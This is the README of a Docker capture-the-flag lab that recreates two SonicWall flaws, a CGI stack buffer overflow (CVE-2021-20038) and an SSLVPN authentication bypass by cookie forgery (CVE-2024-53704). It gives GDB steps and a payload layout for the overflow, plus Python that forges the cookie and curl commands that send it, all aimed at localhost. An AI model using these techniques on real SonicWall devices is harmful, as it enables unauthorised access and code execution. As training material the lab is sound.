# SonicWall Vulnerable Lab

A Docker-based CTF lab simulating two critical SonicWall CVEs with real exploitable vulnerabilities. Both containers replicate SonicWall response patterns (headers, certificates, management paths) so the audit toolkit can also be run against them.

## Architecture

```
https://localhost:8443  →  CVE-2021-20038  (Apache + vulnerable C CGI — Buffer Overflow → RCE)
https://localhost:4433  →  CVE-2024-53704  (Flask SSLVPN — Auth Bypass via Cookie Forgery)
```

## Quick Start

```bash
cd lab
docker-compose up --build -d

# Verify both containers are running
curl -k https://localhost:8443/       # SonicWall SMA100 login page
curl -k https://localhost:4433/       # SSLVPN login page

# When finished
docker-compose down
```

## Challenges

### Challenge 1: CVE-2021-20038 — Stack Buffer Overflow → RCE

**Difficulty:** Hard
**Port:** 8443 (HTTPS), 8080 (HTTP)
**Goal:** Achieve remote code execution and read `/root/flag.txt`

The SonicWall SMA100 series SSL-VPN CGI binaries copy user-supplied query strings into fixed-size stack buffers using `strcpy()` without bounds checking. The binary is compiled with all protections disabled.

**Vulnerable endpoint:** `GET /cgi-bin/sslvpnclient?<payload>`

**Protections disabled:**
- No stack canary (`-fno-stack-protector`)
- Executable stack (`-z execstack`)
- No ASLR (disabled in container)
- No PIE (`-no-pie -fno-pie`)
- 32-bit binary (`-m32`)

#### Approach

1. **Reconnaissance:** Confirm the CGI endpoint responds
   ```bash
   curl -k https://localhost:8443/cgi-bin/sslvpnclient
   # Should get a 302 redirect to /auth.html
   ```

2. **Find the buffer address with GDB:**
   ```bash
   docker exec -it sonicwall-sma100 bash

   # Inside the container:
   export QUERY_STRING="AAAA"
   export REQUEST_METHOD="GET"
   gdb /usr/lib/cgi-bin/sslvpnclient

   (gdb) break process_query
   (gdb) run
   (gdb) print &buffer
   (gdb) info frame
   (gdb) x/x $ebp+4     # Address of saved return pointer
   ```

3. **Determine the offset:**
   - Buffer is 4096 bytes
   - Saved EBP is 4 bytes after the buffer
   - Saved return address is 4 bytes after saved EBP
   - Offset to return address: `4096 + 4 = 4100`

4. **Build the payload:**
   ```
   [NOP sled (large)] + [shellcode] + [padding] + [return address]
   ```
   Return address should point into the NOP sled.

5. **Send via URL-encoded query string:**
   ```python
   import urllib.parse
   encoded = urllib.parse.quote(payload, safe="")
   url = f"https://localhost:8443/cgi-bin/sslvpnclient?{encoded}"
   ```

**Skeleton exploit:** `exploits/skeleton_bof.py`

---

### Challenge 2: CVE-2024-53704 — SSLVPN Authentication Bypass

**Difficulty:** Medium
**Port:** 4433 (HTTPS)
**Goal:** Bypass authentication and access the admin dashboard to get the flag

The SSLVPN server deserializes the `swap` session cookie and verifies its HMAC signature — but only if a specific key exists in the session data. By omitting that key, you can forge arbitrary session cookies.

**Protected endpoints:** `/dashboard`, `/virtual-office/`, `/cgi-bin/welcome`

#### Approach

1. **Reconnaissance:** Observe cookie handling behavior
   ```bash
   # No cookie → redirect to login
   curl -k -v https://localhost:4433/dashboard

   # Random cookie → 401
   curl -k -v --cookie "swap=garbage" https://localhost:4433/dashboard

   # Valid base64 but wrong format → 401
   curl -k -v --cookie "swap=$(echo -n 'test' | base64)" https://localhost:4433/dashboard
   ```

2. **Analyze the cookie format:**
   - The `swap` cookie is base64-encoded JSON
   - The server parses: `base64_decode → json_loads → check fields`
   - Key insight: signature verification is conditional

3. **Forge a session cookie:**
   ```python
   import base64, json
   payload = {"username": "admin", "authenticated": True}
   cookie = base64.b64encode(json.dumps(payload).encode()).decode()
   ```

4. **Bypass authentication:**
   ```bash
   curl -k --cookie "swap=$COOKIE" https://localhost:4433/dashboard
   ```

**Skeleton exploit:** `exploits/skeleton_auth_bypass.py`

---

## Running the Audit Toolkit Against the Lab

The lab containers replicate real SonicWall response patterns, so the existing audit tools work against them:

```bash
# From the project root directory
python3 sonicwall_audit.py -t localhost -p 8443 -v
python3 validate_cves.py -t localhost -p 4433 --cve 2024-53704 -v
```

## Solutions

Working exploits are in `solutions/`. Try the challenges first using the skeletons in `exploits/`.

## Cleanup

```bash
docker-compose down              # Stop containers
docker-compose down --rmi all    # Stop and remove images
```
